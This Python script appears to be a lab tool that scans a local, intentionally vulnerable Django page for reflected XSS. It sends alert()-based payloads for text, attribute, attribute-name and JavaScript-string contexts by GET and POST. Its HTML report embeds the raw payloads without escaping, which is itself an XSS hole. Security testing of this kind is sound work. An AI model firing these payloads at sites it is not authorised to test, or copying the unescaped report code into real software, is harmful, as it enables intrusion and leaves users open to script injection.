import requests
from pathlib import Path
import datetime


# ============================================================
#  Payload Builder
#  Generates different XSS inputs depending on context.
# ============================================================

class PayloadBuilder:
    def __init__(self):
        # nothing to initialize for now, but helpful for extensions
        pass

    def build(self, context_type: str, field: str) -> str:
        """
        Create an input value that tries to break out of the context.
        Supported contexts:
            - text      : inserted directly in HTML output
            - attr      : inside an attribute value
            - attrname  : becomes part of an attribute NAME
            - js        : inside a JavaScript string
        """

        if context_type == "text":
            return f"<script>alert('XSS-{field}-TEXT')</script>"

        if context_type == "attr":
            # closes an attribute value and injects JavaScript
            return f"\" onerror=\"alert('XSS-{field}-ATTR')\" x=\""

        if context_type == "attrname":
            # becomes a new attribute entirely (dangerous)
            return f"onmouseover=alert('XSS-{field}-ATTRNAME')"

        if context_type == "js":
            # attempts to break out of a JS string and run JS
            return f"';alert('XSS-{field}-JS');//"

        return "XSS_TEST_PAYLOAD"


# ============================================================
#  Scanner Class
#  Handles firing requests and checking reflections.
# ============================================================

class ReflectedXSSScanner:
    def __init__(self):
        self.generator = PayloadBuilder()
        self.context_list = ["text", "attr", "attrname", "js"]
        self.scan_log = []

    def run_scan(self, target_url: str, param_list: list):
        """
        target_url: URL of the vulnerable page
        param_list: list of parameter names to inject into (e.g. ["q"])
        """

        for param in param_list:
            for ctx in self.context_list:

                crafted_payload = self.generator.build(ctx, param)

                # -------------------------------
                # Test using GET
                # -------------------------------
                try:
                    get_response = requests.get(target_url, params={param: crafted_payload})
                    get_reflection = crafted_payload in get_response.text
                except Exception:
                    get_reflection = False

                print(f"[GET ]  {param:<6} | {ctx:<10} → {'REFLECTED' if get_reflection else 'no'}")

                self.scan_log.append({
                    "method": "GET",
                    "parameter": param,
                    "context": ctx,
                    "payload": crafted_payload,
                    "reflected": get_reflection,
                    "time": datetime.datetime.utcnow().isoformat()
                })

                # -------------------------------
                # Test using POST
                # -------------------------------
                try:
                    post_response = requests.post(target_url, data={param: crafted_payload})
                    post_reflection = crafted_payload in post_response.text
                except Exception:
                    post_reflection = False

                print(f"[POST]  {param:<6} | {ctx:<10} → {'REFLECTED' if post_reflection else 'no'}")

                self.scan_log.append({
                    "method": "POST",
                    "parameter": param,
                    "context": ctx,
                    "payload": crafted_payload,
                    "reflected": post_reflection,
                    "time": datetime.datetime.utcnow().isoformat()
                })

        print("\nScan finished.\n")

    # ============================================================
    #  Report Writer — saves a simple HTML output file
    # ============================================================

    def save_report(self, file_name="xss_results.html"):
        html_output = """
        <html>
        <head><title>XSS Scan Summary</title></head>
        <body>
        <h2>Reflected XSS Scan Results</h2>
        <table border="1" cellpadding="6" cellspacing="0">
        <tr>
            <th>Timestamp</th>
            <th>Method</th>
            <th>Parameter</th>
            <th>Context</th>
            <th>Injected Payload</th>
            <th>Reflected?</th>
        </tr>
        """

        for entry in self.scan_log:
            html_output += f"""
            <tr>
                <td>{entry['time']}</td>
                <td>{entry['method']}</td>
                <td>{entry['parameter']}</td>
                <td>{entry['context']}</td>
                <td><code>{entry['payload']}</code></td>
                <td>{'YES' if entry['reflected'] else 'NO'}</td>
            </tr>
            """

        html_output += "</table></body></html>"

        Path(file_name).write_text(html_output, encoding="utf-8")
        print(f"HTML report successfully stored at: {file_name}")


# ============================================================
#  Execution Block
# ============================================================

if __name__ == "__main__":
    # URL of your intentionally vulnerable Django page
    test_url = "http://127.0.0.1:8000/"

    # Parameters to probe
    tested_params = ["q"]

    tool = ReflectedXSSScanner()
    tool.run_scan(test_url, tested_params)

    tool.save_report("xss_report.html")
